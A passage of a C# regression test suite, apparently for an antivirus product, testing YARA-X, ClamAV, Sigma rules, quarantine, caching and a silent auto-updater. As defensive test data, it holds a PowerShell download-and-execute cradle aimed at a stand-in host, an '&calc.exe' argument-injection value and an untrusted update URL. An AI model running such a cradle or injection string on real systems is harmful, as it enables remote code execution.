        $"corrupt={sigmaCorruptOk}, benignHits={benignHits.Count}, probeHits={probeHits.Count}, concurrent={sigmaConcurrentOk}");

    // 18. YARA-X Cancellation & Deleted Rule Recompile
    var yaraTestRules = Path.Combine(tempRoot, "yara_rules_dyn");
    var yaraTestData = Path.Combine(tempRoot, "yara_data_dyn");
    Directory.CreateDirectory(yaraTestRules);
    var rule1Path = Path.Combine(yaraTestRules, "r1.yar");
    var rule2Path = Path.Combine(yaraTestRules, "r2.yar");
    File.WriteAllText(rule1Path, "rule SG_Test_Alpha { strings: $a = \"SG_UNIQUE_ALPHA_MARKER_771\" condition: $a }");
    File.WriteAllText(rule2Path, "rule SG_Test_Beta  { strings: $b = \"SG_UNIQUE_BETA_MARKER_882\" condition: $b }");

    var dynYara = new YaraXEngine(yaraTestRules, yaraTestData);
    var betaProbe = Path.Combine(samplesDir, "beta_marker.txt");
    File.WriteAllText(betaProbe, "hello SG_UNIQUE_BETA_MARKER_882 world");
    var hitsBeforeDelete = await dynYara.ScanFileAsync(betaProbe);
    File.Delete(rule2Path);
    var hitsAfterDelete = await dynYara.ScanFileAsync(betaProbe);
    AssertCheck(hitsBeforeDelete.Any(h => h.RuleName == "SG_Test_Beta") && hitsAfterDelete.Count == 0,
        "回歸 #18a: YARA-X 刪除規則檔後自動偵測並重編譯 .yarc（無殘留舊規則）",
        $"刪除前={hitsBeforeDelete.Count}, 刪除後={hitsAfterDelete.Count}");

    using var preCanceled = new CancellationTokenSource();
    preCanceled.Cancel();
    bool yaraCanceledCleanly = false;
    try
    {
        await dynYara.ScanBatchAsync([betaProbe, pyStealerProbe], lowCpuMode: true, preCanceled.Token);
    }
    catch (OperationCanceledException)
    {
        yaraCanceledCleanly = true;
    }
    AssertCheck(yaraCanceledCleanly, "回歸 #18b: YARA-X 取消掃描正確拋出 OperationCanceledException");

    // 19. ClamAV Unicode/Chinese Path Config Integrity
    var unicodeAppData = Path.Combine(tempRoot, "使用者資料_中文測試");
    var unicodeClam = new ClamAvEngine(unicodeAppData);
    var clamdConfText = File.ReadAllText(unicodeClam.ClamdConfigPath, Encoding.UTF8);
    var freshConfText = File.ReadAllText(unicodeClam.FreshClamConfigPath, Encoding.UTF8);
    AssertCheck(clamdConfText.Contains("使用者資料_中文測試") && freshConfText.Contains("使用者資料_中文測試") && !clamdConfText.Contains('?'),
        "回歸 #19: ClamAV 設定檔支援中文／Unicode 使用者路徑（UTF-8 無亂碼）");

    // 20. AppUpdateService Security & Validation (no network calls for invalid inputs)
    var updater = new AppUpdateService();
    var badRepo1 = await updater.CheckForUpdatesAsync("");
    var badRepo2 = await updater.CheckForUpdatesAsync("/");
    var badRepo3 = await updater.CheckForUpdatesAsync("owner/repo/../evil");
    var badRepo4 = await updater.CheckForUpdatesAsync("owner/repo?foo=bar");
    bool repoValidationOk = !badRepo1.Success && !badRepo2.Success && !badRepo3.Success && !badRepo4.Success;

    var dlNotAvailable = await updater.DownloadAndStageUpdateAsync(new AppUpdateCheckResult { IsUpdateAvailable = false });
    var dlHttp = await updater.DownloadAndStageUpdateAsync(new AppUpdateCheckResult
    {
        IsUpdateAvailable = true,
        DownloadUrl = "http://github.com/owner/repo/releases/download/v2.0.0/SentinelGuard-app.zip",
        DownloadAssetName = "SentinelGuard-app.zip",
        Sha256AssetUrl = "https://github.com/owner/repo/releases/download/v2.0.0/SentinelGuard-app.zip.sha256"
    });
    var dlUntrustedHost = await updater.DownloadAndStageUpdateAsync(new AppUpdateCheckResult
    {
        IsUpdateAvailable = true,
        DownloadUrl = "https://evil.example.com/SentinelGuard-app.zip",
        DownloadAssetName = "SentinelGuard-app.zip",
        Sha256AssetUrl = "https://evil.example.com/SentinelGuard-app.zip.sha256"
    });
    var dlMissingSha = await updater.DownloadAndStageUpdateAsync(new AppUpdateCheckResult
    {
        IsUpdateAvailable = true,
        DownloadUrl = "https://github.com/owner/repo/releases/download/v2.0.0/SentinelGuard-app.zip",
        DownloadAssetName = "SentinelGuard-app.zip",
        Sha256AssetUrl = ""
    });
    bool dlSecurityOk = !dlNotAvailable.Success && !dlHttp.Success && !dlUntrustedHost.Success && !dlMissingSha.Success;
    bool versionMatrixOk =
        !AppUpdateService.IsNewerVersion("1.0.2", "v1.0.2") &&
        !AppUpdateService.IsNewerVersion("1.2.0", "v1.2") &&
        !AppUpdateService.IsNewerVersion("1.2", "v1.2.0") &&
        AppUpdateService.IsNewerVersion("1.0.2", "v2") &&
        AppUpdateService.IsNewerVersion("1.0.9", "v1.0.10") &&
        AppUpdateService.IsNewerVersion("1.2.0-beta.1", "v1.2.0") &&
        !AppUpdateService.IsNewerVersion("1.2.0", "v1.2.0-beta.1") &&
        !AppUpdateService.IsNewerVersion("1.0.2", "not-a-version");
    AssertCheck(repoValidationOk && dlSecurityOk && versionMatrixOk,
        "回歸 #20: AppUpdateService Repo 格式驗證 + HTTPS/GitHub 網域 + 強制 SHA-256 + 版本比對邊界",
        $"repoGuard={repoValidationOk}, dlGuard={dlSecurityOk}, versionMatrix={versionMatrixOk}");

    // 21. CloudReputationService Boundary (empty / short hash must not crash)
    var cloud = new CloudReputationService();
    bool cloudSafe = true;
    try
    {
        var cEmpty = await cloud.LookupHashAsync("");
        var cShort = await cloud.LookupHashAsync("abc123");
        cloudSafe = cEmpty is null && cShort is null;
    }
    catch (Exception ex)
    {
        cloudSafe = false;
        Console.WriteLine($"    Cloud boundary error: {ex.Message}");
    }
    AssertCheck(cloudSafe, "回歸 #21: CloudReputationService 空白與短雜湊邊界安全");

    // 22. Silent Staged Auto-Update (relaunch argument sanitization, staging guard & default setting)
    bool defaultSilentOn = AppSettings.CreateDefault().SilentAutoUpdateApp;
    string argsMinNotify = AppUpdateService.BuildRelaunchArguments(relaunchMinimized: true, notifyUpdatedVersion: "v1.0.4&calc.exe");
    string argsPlain = AppUpdateService.BuildRelaunchArguments(relaunchMinimized: false, notifyUpdatedVersion: null);
    var stageMissingSha = await updater.StageUpdateAsync(new AppUpdateCheckResult
    {
        IsUpdateAvailable = true,
        LatestVersion = "9.9.9",
        DownloadUrl = "https://github.com/owner/repo/releases/download/v9.9.9/SentinelGuard-app.zip",
        DownloadAssetName = "SentinelGuard-app.zip",
        Sha256AssetUrl = ""
    });
    var launchInvalid = updater.LaunchStagedUpdate(new StagedAppUpdate
    {
        Version = "9.9.9",
        PayloadDirectory = Path.Combine(tempRoot, "nonexistent_payload"),
        TargetExecutablePath = Path.Combine(tempRoot, "SentinelGuard.exe"),
        TargetDirectory = tempRoot
    });
    bool silentUpdaterOk =
        defaultSilentOn &&
        argsMinNotify == "--minimized --updated-to 1.0.4calc.exe" &&
        !argsMinNotify.Contains('&') &&
        argsPlain == string.Empty &&
        !stageMissingSha.Success &&
        stageMissingSha.Staged is null &&
        !launchInvalid.Success;
    AssertCheck(silentUpdaterOk,
        "回歸 #22: 靜默自動更新參數過濾、預下載校驗與空載荷防呆",
        $"defaultOn={defaultSilentOn}, args='{argsMinNotify}'");
    // ==================== PART C: HEALTH-CHECK REGRESSIONS ====================
    Console.WriteLine();
    Console.WriteLine("--- Health-check Regression Tests ---");

    // 23. Quarantine must never lose the user's data
    var qsDir = Path.Combine(tempRoot, "quarantine_safety");
    var qsFiles = Path.Combine(qsDir, "files");
    Directory.CreateDirectory(qsFiles);
    var qs = new QuarantineService(Path.Combine(qsDir, "appdata"));
    var qsIndex = Path.Combine(qs.VaultDirectory, "vault_index.json");

    // 23a. Index cannot be written -> the original must survive
    var survivor = Path.Combine(qsFiles, "survivor.txt");
    File.WriteAllText(survivor, "must survive");
    Directory.CreateDirectory(qsIndex); // a directory in its place makes every index write fail
    var (noIndexOk, noIndexMsg, _) = qs.QuarantineFile(new FileScanReport { FilePath = survivor });
    Directory.Delete(qsIndex);
    AssertCheck(!noIndexOk && File.Exists(survivor) && File.ReadAllText(survivor) == "must survive" && qs.GetAllRecords().Count == 0,
        "回歸 #23a: 隔離索引寫入失敗時保留原始檔案", noIndexMsg);

    // 23b. Corrupted index -> recovered from backup, still restorable after another quarantine
    var keyFile = Path.Combine(qsFiles, "key_holder.txt");
    File.WriteAllText(keyFile, "key holder");
    var (_, _, keyRec) = qs.QuarantineFile(new FileScanReport { FilePath = keyFile });
    File.WriteAllText(qsIndex, "{ truncated");
    var laterFile = Path.Combine(qsFiles, "later.txt");
    File.WriteAllText(laterFile, "later");
    qs.QuarantineFile(new FileScanReport { FilePath = laterFile });
    var keyRestore = qs.RestoreFile(keyRec!.Id);
    AssertCheck(keyRestore.Success && File.ReadAllText(keyFile) == "key holder" && qs.GetAllRecords().Count == 1,
        "回歸 #23b: 隔離索引損毀後可由備份救回金鑰", keyRestore.Message);

    // 23c. File changed between scan and quarantine -> stale report hash must not block restore
    var changedFile = Path.Combine(qsFiles, "changed.txt");
    File.WriteAllText(changedFile, "changed after scan");
    var (_, _, changedRec) = qs.QuarantineFile(new FileScanReport { FilePath = changedFile, Sha256 = new string('a', 64) });
    AssertCheck(qs.RestoreFile(changedRec!.Id).Success && File.ReadAllText(changedFile) == "changed after scan",
        "回歸 #23c: 掃描後內容變更的檔案仍可還原");

    // 24. UTF-16 and padded scripts must not evade the script heuristics
    const string cradle = "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/x')";
    var utf16Script = Path.Combine(fuzzDir, "utf16.ps1");
    File.WriteAllText(utf16Script, cradle, Encoding.Unicode);
    var paddedScript = Path.Combine(fuzzDir, "padded.ps1");
    File.WriteAllText(paddedScript, cradle + "\n#" + new string('x', 3 * 1024 * 1024));
    AssertCheck(
        peAnalyzer.Analyze(utf16Script, false).Evidences.Any(e => e.RuleName == "PowerShell_Download_And_Execute") &&
        peAnalyzer.Analyze(paddedScript, false).Evidences.Any(e => e.RuleName == "PowerShell_Download_And_Execute"),
        "回歸 #24: UTF-16 編碼與大量填充的惡意腳本仍可偵測");

    // 25. Cached clean verdicts expire when rules change, and engine failures are never cached
    var cacheRules = Path.Combine(tempRoot, "cache_rules");
    Directory.CreateDirectory(Path.Combine(cacheRules, "yara"));
    File.WriteAllText(Path.Combine(cacheRules, "yara", "a.yar"), "rule SG_Unrelated { strings: $a = \"SG_NOTHING_HERE\" condition: $a }");
    var cacheProbe = Path.Combine(tempRoot, "cache_probe.txt");
    File.WriteAllText(cacheProbe, "contains SG_NEWLY_KNOWN_THREAT");
    using (var cacheOrch = new ScanOrchestrator(cacheRules, Path.Combine(tempRoot, "cache_appdata")))
    {
        var first = await cacheOrch.ScanFileAsync(cacheProbe);
        var second = await cacheOrch.ScanFileAsync(cacheProbe);
        File.WriteAllText(Path.Combine(cacheRules, "yara", "b.yar"),
            "rule SG_New { meta: score = 90 strings: $a = \"SG_NEWLY_KNOWN_THREAT\" condition: $a }");
        await Task.Delay(2500); // rule fingerprint is remembered for 2 s
        var third = await cacheOrch.ScanFileAsync(cacheProbe);
        AssertCheck(!first.FromCache && !first.IsIncomplete && second.FromCache && third.Evidences.Any(e => e.RuleName == "SG_New"),
            "回歸 #25a: 新增規則後，先前判定安全的快取自動失效並重新掃描",
            $"first={first.Summary}, second.FromCache={second.FromCache}, third={third.Summary}");

        // 25b. Oversized files are reported as not scanned rather than safe
        cacheOrch.Settings.Current.MaxScanFileSizeMb = 1;
        var bigDir = Path.Combine(tempRoot, "big");
        Directory.CreateDirectory(bigDir);
        var bigFile = Path.Combine(bigDir, "big.bin");
        File.WriteAllBytes(bigFile, new byte[2 * 1024 * 1024]);
        var bigReport = await cacheOrch.ScanFileAsync(bigFile);
        var bigFolder = await cacheOrch.ScanFoldersAsync([bigDir]);
        AssertCheck(bigReport.NotScanned && bigReport.ThreatLevelDisplay == "未掃描" && bigFolder.Count == 1 && bigFolder[0].NotScanned,
            "回歸 #25b: 超過大小上限的檔案標示為未掃描而非安全", bigReport.Summary);
    }

    using (var stampCache = new ScanCacheService(Path.Combine(tempRoot, "stamp_cache")))
    {
        stampCache.UpsertCleanReport(new FileScanReport { FilePath = "incomplete", FileSize = 1, IsIncomplete = true }, 1);
        stampCache.UpsertCleanReport(new FileScanReport { FilePath = "no_clam", FileSize = 1 }, 1, "e1");
        stampCache.UpsertCleanReport(new FileScanReport { FilePath = "with_clam", FileSize = 1 }, 1, "e1", "db1");
        AssertCheck(
            !stampCache.TryGetCachedCleanReport("incomplete", 1, 1, out _) &&
            stampCache.TryGetCachedCleanReport("no_clam", 1, 1, out _, "e1") &&
            !stampCache.TryGetCachedCleanReport("no_clam", 1, 1, out _, "e1", "db1") &&
            stampCache.TryGetCachedCleanReport("with_clam", 1, 1, out _, "e1", "db1") &&
            !stampCache.TryGetCachedCleanReport("with_clam", 1, 1, out _, "e1", "db2"),
            "回歸 #25c: 引擎失敗不寫入快取，病毒庫更新後 ClamAV 結果需重驗");
    }

    // 26. Realtime protection scans the FINAL content of a slowly written file
    var slowDir = Path.Combine(tempRoot, "slow_writes");
    Directory.CreateDirectory(slowDir);
    var slowFile = Path.Combine(slowDir, "slow_probe.ps1");
    var slowHit = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
    orch.Settings.Current.MonitoredFolders = [slowDir];
    orch.RealtimeMonitor.FileScanned += rep =>
    {
        if (rep.FilePath.Equals(slowFile, StringComparison.OrdinalIgnoreCase) && rep.ThreatLevel >= ThreatLevel.High) slowHit.TrySetResult();
    };
    orch.RealtimeMonitor.Start();
    File.WriteAllText(slowFile, "# harmless header\n");
    await Task.Delay(1500); // past the first scan, inside the old 2 s window that discarded events
    File.AppendAllText(slowFile, cradle);
    var slowDone = await Task.WhenAny(slowHit.Task, Task.Delay(10_000));
    orch.RealtimeMonitor.Stop();
    AssertCheck(slowDone == slowHit.Task, "回歸 #26: 分段寫入檔案的最終內容仍會被即時掃描");

    // 27. Process monitor without Sysmon sees command lines, so argument-based Sigma rules can fire
    var sigmaSeen = new TaskCompletionSource<BehaviorAlert>(TaskCreationOptions.RunContinuationsAsynchronously);
    var marker = $"SG_CMDLINE_{Guid.NewGuid():N}";
    var cmdRules = Path.Combine(tempRoot, "cmdline_sigma.json");
    File.WriteAllText(cmdRules, $$"""[{"Id":"CMD","Name":"cmd","EventIds":[1],"CommandLineContainsAny":["{{marker}}"]}]""");
    using (var monitor = new SysmonMonitorService(new SigmaRuleEngine(cmdRules)))
    {
        monitor.AlertRaised += a => sigmaSeen.TrySetResult(a);
        monitor.Start();
        await Task.Delay(1000);
        var cmdExe = Path.Combine(Environment.SystemDirectory, "cmd.exe");
        using var child = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(cmdExe, $"/c ping -n 30 127.0.0.1 >nul & rem {marker}")
            { UseShellExecute = false, CreateNoWindow = true })!;
        await Task.WhenAny(sigmaSeen.Task, Task.Delay(10_000));
        bool seen = sigmaSeen.Task.IsCompletedSuccessfully;
        AssertCheck(seen, "回歸 #27: 未安裝 Sysmon 時仍可取得命令列比對 Sigma 規則",
            seen ? sigmaSeen.Task.Result.CommandLine : "逾時");

        // 28. A reused PID (name differs from the alert) must never be killed
        var wrongName = ProcessActionService.TerminateProcess(child.Id, "powershell.exe");
        bool stillAlive = !child.HasExited;
        var rightName = ProcessActionService.TerminateProcess(child.Id, "cmd.exe");
        AssertCheck(!wrongName.Success && stillAlive && rightName.Success,
            "回歸 #28: PID 已被其他行程重用時拒絕終止", wrongName.Message);
    }

    // 29. A fake svchost.exe outside the Windows directory is not protected from termination
    var fakeSvchost = Path.Combine(tempRoot, "svchost.exe");
    File.Copy(Path.Combine(Environment.SystemDirectory, "ping.exe"), fakeSvchost);
    using (var fake = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(fakeSvchost, "-n 20 127.0.0.1")
        { UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true })!)
    {
        var killFake = ProcessActionService.TerminateProcess(fake.Id);
        var realSvchost = System.Diagnostics.Process.GetProcessesByName("svchost").First(p => p.Id != fake.Id);
        var suspendReal = ProcessActionService.SuspendProcess(realSvchost.Id);
        AssertCheck(killFake.Success && !suspendReal.Success, "回歸 #29: 可終止冒名 svchost.exe，真正的系統行程仍受保護", killFake.Message);
    }

    // 30. Update swap script, executed for real: success path, and rollback when a file stays locked
    static string ReadShared(string file)
    {
        try
        {
            using var reader = new StreamReader(new FileStream(file, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete));
            return reader.ReadToEnd().Trim();
        }
        catch (IOException) { return "(unreadable)"; }
    }

    // holdNewFile: keeps b_new.dll open like a scanner would, either until the first rollback pass is over or for good
    async Task<(string Target, bool Finished, string Script, bool Held)> RunSwapAsync(string name, bool lockTarget,
        bool holdNewFile = false, bool releaseNewFile = true, int maxAttempts = 2)
    {
        var root = Path.Combine(tempRoot, name);
        var target = Path.Combine(root, "app & (x) 100%");
        var stage = Path.Combine(root, "stage");
        var payload = Path.Combine(stage, "files");
        var backup = Path.Combine(stage, "backup");
        Directory.CreateDirectory(target);
        Directory.CreateDirectory(Path.Combine(payload, "rules"));
        Directory.CreateDirectory(backup);
        foreach (var f in new[] { "a.txt", "z.txt" })
        {
            File.WriteAllText(Path.Combine(target, f), "old");
            File.WriteAllText(Path.Combine(backup, f), "old");
            File.WriteAllText(Path.Combine(payload, f), "new");
        }
        File.WriteAllText(Path.Combine(payload, "rules", "r.yar"), "new");
        // Only the new version has this one; xcopy copies it before it reaches the locked z.txt
        File.WriteAllText(Path.Combine(payload, "b_new.dll"), "new");
        // Stands for a file already replaced that sorts after the locked one: the restore must get past z.txt
        if (lockTarget)
        {
            File.WriteAllText(Path.Combine(target, "zz.txt"), "new");
            File.WriteAllText(Path.Combine(backup, "zz.txt"), "old");
        }
        // The relaunched "app" is a copy of this test executable, which records its arguments
        foreach (var f in Directory.GetFiles(AppContext.BaseDirectory)) File.Copy(f, Path.Combine(target, Path.GetFileName(f)));
        var launcher = Path.Combine(target, "SentinelGuard.Tests.exe");
        var argsTxt = Path.Combine(target, "args.txt");

        var script = AppUpdateService.BuildSwapScript(new StagedAppUpdate
        {
            Version = "9.9.9", StageDirectory = stage, PayloadDirectory = payload,
            TargetDirectory = target, TargetExecutablePath = launcher
        }, backup, relaunchMinimized: true, notifyUpdatedVersion: true, maxAttempts: maxAttempts);
        var bat = Path.Combine(root, "swap.bat");
        File.WriteAllText(bat, script, new UTF8Encoding(false));

        using var hold = lockTarget ? new FileStream(Path.Combine(target, "z.txt"), FileMode.Open, FileAccess.Read, FileShare.Read) : null;
        var psi = new System.Diagnostics.ProcessStartInfo(Path.Combine(Environment.SystemDirectory, "cmd.exe"), $"/c \"\"{bat}\"\"")
            { UseShellExecute = false, CreateNoWindow = true };
        psi.Environment["SG_TEST_ARGS_FILE"] = argsTxt;
        using var proc = System.Diagnostics.Process.Start(psi)!;
        FileStream? scanner = null;
        bool held = false;
        if (holdNewFile)
        {
            var clock = System.Diagnostics.Stopwatch.StartNew();
            while (scanner is null && clock.Elapsed.TotalSeconds < 15)
            {
                try { scanner = new FileStream(Path.Combine(target, "b_new.dll"), FileMode.Open, FileAccess.Read, FileShare.Read); }
                catch (IOException) { await Task.Delay(20); }
            }
            // a.txt reads "old" again only after the restore, which follows the first delete attempt
            while (scanner is not null && !held && clock.Elapsed.TotalSeconds < 15)
            {
                held = ReadShared(Path.Combine(target, "a.txt")) == "old";
                if (!held) await Task.Delay(20);
            }
            if (releaseNewFile) scanner?.Dispose();
        }
        using var keptOpen = scanner;
        await Task.WhenAny(proc.WaitForExitAsync(), Task.Delay(20_000));
        for (int i = 0; i < 100 && !File.Exists(argsTxt); i++) await Task.Delay(100);
        await Task.Delay(300);
        return (target, !Directory.Exists(stage) && File.Exists(argsTxt), script, held);
    }

    var swapResults = await Task.WhenAll(RunSwapAsync("swap_ok", false), RunSwapAsync("swap_locked", true),
        RunSwapAsync("swap_scanned", true, holdNewFile: true, maxAttempts: 8),
        RunSwapAsync("swap_held", true, holdNewFile: true, releaseNewFile: false, maxAttempts: 4));
    string ReadIn(int i, string f) => File.Exists(Path.Combine(swapResults[i].Target, f)) ? File.ReadAllText(Path.Combine(swapResults[i].Target, f)).Trim() : "(missing)";
    AssertCheck(swapResults[0].Finished && ReadIn(0, "a.txt") == "new" && ReadIn(0, "z.txt") == "new" &&
                File.Exists(Path.Combine(swapResults[0].Target, "rules", "r.yar")) && ReadIn(0, "b_new.dll") == "new" &&
                ReadIn(0, "args.txt") == "--minimized --updated-to 9.9.9",
        "回歸 #30a: 更新腳本實際替換檔案並重新啟動", $"a={ReadIn(0, "a.txt")}, args={ReadIn(0, "args.txt")}");
    static bool Deletes(string script, string file) =>
        script.Split("\r\n").Any(line => line.StartsWith("del /f", StringComparison.Ordinal) && line.Contains($"\\{file}\""));

    // A payload file whose target path is a folder of the user's: del on a folder would empty it
    var clashTarget = Path.Combine(tempRoot, "swap_clash", "app");
    var clashPayload = Path.Combine(tempRoot, "swap_clash", "files");
    Directory.CreateDirectory(Path.Combine(clashTarget, "userdir"));
    Directory.CreateDirectory(clashPayload);
    File.WriteAllText(Path.Combine(clashPayload, "userdir"), "new");
    File.WriteAllText(Path.Combine(clashPayload, "added.dll"), "new");
    var clashScript = AppUpdateService.BuildSwapScript(new StagedAppUpdate
    {
        Version = "9.9.9", StageDirectory = Path.Combine(tempRoot, "swap_clash"), PayloadDirectory = clashPayload,
        TargetDirectory = clashTarget, TargetExecutablePath = Path.Combine(clashTarget, "SentinelGuard.exe")
    }, Path.Combine(tempRoot, "swap_clash", "backup"), relaunchMinimized: false, notifyUpdatedVersion: false);
    bool onlyNewFilesListed = Deletes(swapResults[1].Script, "b_new.dll") && !Deletes(swapResults[1].Script, "a.txt") &&
        !Deletes(swapResults[1].Script, "z.txt") && Deletes(clashScript, "added.dll") && !Deletes(clashScript, "userdir");

    AssertCheck(swapResults[1].Finished && ReadIn(1, "a.txt") == "old" && ReadIn(1, "z.txt") == "old" &&
                ReadIn(1, "b_new.dll") == "(missing)" && !File.Exists(Path.Combine(swapResults[1].Target, "rules", "r.yar")) &&
                ReadIn(1, "args.txt") == "--minimized --update-failed 9.9.9" && ReadIn(1, "zz.txt") == "old" && onlyNewFilesListed &&
                swapResults[2].Held && swapResults[2].Finished && ReadIn(2, "b_new.dll") == "(missing)" &&
                swapResults[3].Held && swapResults[3].Finished && ReadIn(3, "a.txt") == "old" && ReadIn(3, "b_new.dll") == "new",
        "回歸 #30b: 更新失敗時還原舊版並如實回報", $"a={ReadIn(1, "a.txt")}, b_new={ReadIn(1, "b_new.dll")}, zz={ReadIn(1, "zz.txt")}, " +
        $"listed={onlyNewFilesListed}, scanned={swapResults[2].Held}/{swapResults[2].Finished}/{ReadIn(2, "b_new.dll")}, " +
        $"held={swapResults[3].Held}/{swapResults[3].Finished}/{ReadIn(3, "b_new.dll")}, args={ReadIn(1, "args.txt")}");

    // 31. Every shipped rule file is embedded, so an install without a rules folder still has the full set
    var shipped = Directory.GetFiles(rulesDir, "*", SearchOption.AllDirectories).Select(Path.GetFileName).ToList();
    var embedded = typeof(ScanOrchestrator).Assembly.GetManifestResourceNames();
    var notEmbedded = shipped.Where(f => !embedded.Any(r => r.EndsWith("." + f, StringComparison.Ordinal))).ToList();
    AssertCheck(notEmbedded.Count == 0, "回歸 #31: 所有隨附規則檔皆已內嵌", string.Join(", ", notEmbedded));

    // ==================== PART D: FINAL REVIEW REGRESSIONS ====================

    // 32. yr.exe reports a timeout or an unreadable file but exits with 0, or does not exit at all
    var yrRules = Path.Combine(tempRoot, "yr_rules");
    Directory.CreateDirectory(Path.Combine(yrRules, "yara"));
    // The endless rule only applies to files that ask for it, so its cost does not depend on the machine
    File.WriteAllText(Path.Combine(yrRules, "yara", "probe.yar"), """
        rule SG_Probe { strings: $a = "SG_FIND_ME" condition: $a }
        rule SG_Endless { strings: $s = "SG_NEVER_ENDS" condition: $s and
            for any i in (0..100000000) : (for any j in (0..100000000) : (uint8(i % 7) + uint8(j % 5) == 1000)) }
        """);
    using (var yrOrch = new ScanOrchestrator(yrRules, Path.Combine(tempRoot, "yr_appdata")))
    {
        yrOrch.Settings.Current.LowCpuModeEnabled = false; // --cpu-limit makes yr sleep three times the scan time
        yrOrch.YaraX.RunTimeout = TimeSpan.FromSeconds(1);

        // 32a. More files than yr's queue holds, and both of its threads stuck on the first two
        var manyDir = Path.Combine(tempRoot, "yr_many");
        Directory.CreateDirectory(manyDir);
        for (int i = 1; i <= 210; i++)
        {
            File.WriteAllText(Path.Combine(manyDir, $"{i:000}.txt"), i switch { 1 or 2 => "SG_NEVER_ENDS", 60 or 210 => "SG_FIND_ME", _ => $"plain {i}" });
        }
        List<FileScanReport> many = [];
        string manyNote = "";
        using (var hangGuard = new CancellationTokenSource(TimeSpan.FromSeconds(30)))
        {
            var clock = System.Diagnostics.Stopwatch.StartNew();
            try { many = await yrOrch.ScanFoldersAsync([manyDir], cancellationToken: hangGuard.Token); }
            catch (OperationCanceledException) { manyNote = "HUNG, "; }
            manyNote += $"{clock.Elapsed.TotalSeconds:F1}s";
        }
        var unsure = many.Where(r => r.IsIncomplete).Select(r => r.FileName).Order().ToList();
        var found = many.Where(r => r.Evidences.Count(e => e.RuleName == "SG_Probe") == 1).Select(r => r.FileName).Order().ToList();
        AssertCheck(many.Count == 210 && unsure.SequenceEqual(["001.txt", "002.txt"]) && found.SequenceEqual(["060.txt", "210.txt"]),
            "回歸 #32a: YARA-X 逾時後會分批重試，只有真正無法完成的檔案標示為未完成",
            $"{manyNote}, files={many.Count}, incomplete=[{string.Join(",", unsure.Take(5))}], hits=[{string.Join(",", found)}]");

        // 32b. An unfinished scan is never presented as safe
        var unfinished = new FileScanReport { FilePath = "x", IsIncomplete = true };
        var totals = FileScanReport.DescribeTotals([unfinished, new FileScanReport { FilePath = "y" }]);
        AssertCheck(unfinished.ThreatLevelDisplay != "安全" && totals.Contains("1 個檔案未能完整檢查") &&
                    new FileScanReport { FilePath = "y" }.ThreatLevelDisplay == "安全" &&
                    FileScanReport.DescribeTotals([new FileScanReport { FilePath = "y" }]).EndsWith("未發現威脅。"),
            "回歸 #32b: 未完成的掃描不得顯示為安全", $"{unfinished.ThreatLevelDisplay}; {totals}");

        // 32c. An error about one file affects only that file
        string InMany(int i) => Path.Combine(manyDir, $"{i:000}.txt");
        var goneFile = Path.Combine(manyDir, "gone.txt");
        using (new FileStream(InMany(4), FileMode.Open, FileAccess.Read, FileShare.None))
        {
            var (errorHits, errorFiles) = await yrOrch.YaraX.ScanBatchWithStatusAsync([InMany(3), goneFile, InMany(4), InMany(60)], lowCpuMode: false);
            AssertCheck(errorFiles.SetEquals([goneFile, InMany(4)]) && errorHits.ContainsKey(InMany(60)),
                "回歸 #32c: 批次中遺失或鎖定的檔案只影響自己", string.Join(",", errorFiles.Select(Path.GetFileName)));
        }

        // 32d. Single files: a timeout is not a clean result, and cancelling kills yr.exe at once
        var (_, endlessDone) = await yrOrch.YaraX.ScanFileWithStatusAsync(InMany(1), lowCpuMode: false);
        yrOrch.YaraX.RunTimeout = TimeSpan.FromSeconds(60);
        bool cancelThrew = false;
        var cancelClock = System.Diagnostics.Stopwatch.StartNew();
        using (var cancelSoon = new CancellationTokenSource(TimeSpan.FromSeconds(1)))
        {
            try { await yrOrch.YaraX.ScanBatchWithStatusAsync([InMany(1), InMany(2)], lowCpuMode: false, cancelSoon.Token); }
            catch (OperationCanceledException) { cancelThrew = true; }
        }
        for (int i = 0; i < 20 && System.Diagnostics.Process.GetProcessesByName("yr").Length > 0; i++) await Task.Delay(100);
        AssertCheck(!endlessDone && cancelThrew && cancelClock.Elapsed.TotalSeconds < 5 && System.Diagnostics.Process.GetProcessesByName("yr").Length == 0,
            "回歸 #32d: 單檔逾時回報未完成，取消時立即終止 yr.exe", $"completed={endlessDone}, canceled={cancelThrew} after {cancelClock.Elapsed.TotalSeconds:F1}s");

        // 32e. On Windows yr.exe expands wildcards in its arguments: "[ab].txt" would scan a.txt instead
        yrOrch.YaraX.RunTimeout = null;
        var globDir = Path.Combine(tempRoot, "yr_glob");
        Directory.CreateDirectory(globDir);
        File.WriteAllText(Path.Combine(globDir, "a.txt"), "plain");
        var globFile = Path.Combine(globDir, "[ab].txt");
        File.WriteAllText(globFile, "SG_FIND_ME");
        var (globHits, _) = await yrOrch.YaraX.ScanFileWithStatusAsync(globFile, lowCpuMode: false);
        AssertCheck(globHits.Any(h => h.RuleName == "SG_Probe"), "回歸 #32e: 檔名含萬用字元時仍掃描正確的檔案");

        // 33. Files between 30 MB and the configured limit
        var largeDir = Path.Combine(tempRoot, "yr_large");
        Directory.CreateDirectory(largeDir);
        var largeFile = Path.Combine(largeDir, "large.dat");
        using (var fs = new FileStream(largeFile, FileMode.Create))
        {
            fs.SetLength(31457280);
            fs.Position = fs.Length;
            fs.Write("SG_FIND_ME"u8);
        }
        var largeSingle = await yrOrch.ScanFileAsync(largeFile);
        var largeFolder = await yrOrch.ScanFoldersAsync([largeDir]);
        AssertCheck(largeSingle.Evidences.Any(e => e.RuleName == "SG_Probe") && largeFolder.Single().Evidences.Any(e => e.RuleName == "SG_Probe"),
            "回歸 #33: 超過 30 MB 但未達設定上限的檔案仍由 YARA 掃描", $"{largeSingle.Summary}; {largeFolder.Single().Summary}");

        // 34. Evidence found before the file was locked or removed still counts
        List<EvidenceItem> yaraHit = [new() { Layer = "L1-YARA", Engine = "YARA-X", RuleName = "SG_Probe", ScoreDelta = 65 }];
        FileScanReport lockedHit, lockedPlain;
        using (new FileStream(InMany(5), FileMode.Open, FileAccess.Read, FileShare.None))
        {
            lockedHit = await yrOrch.ScanFileAsync(InMany(5), precomputedYaraHits: yaraHit, skipIndividualYara: true);
            lockedPlain = await yrOrch.ScanFileAsync(InMany(5), forceDeepScan: true, skipIndividualYara: true);
        }
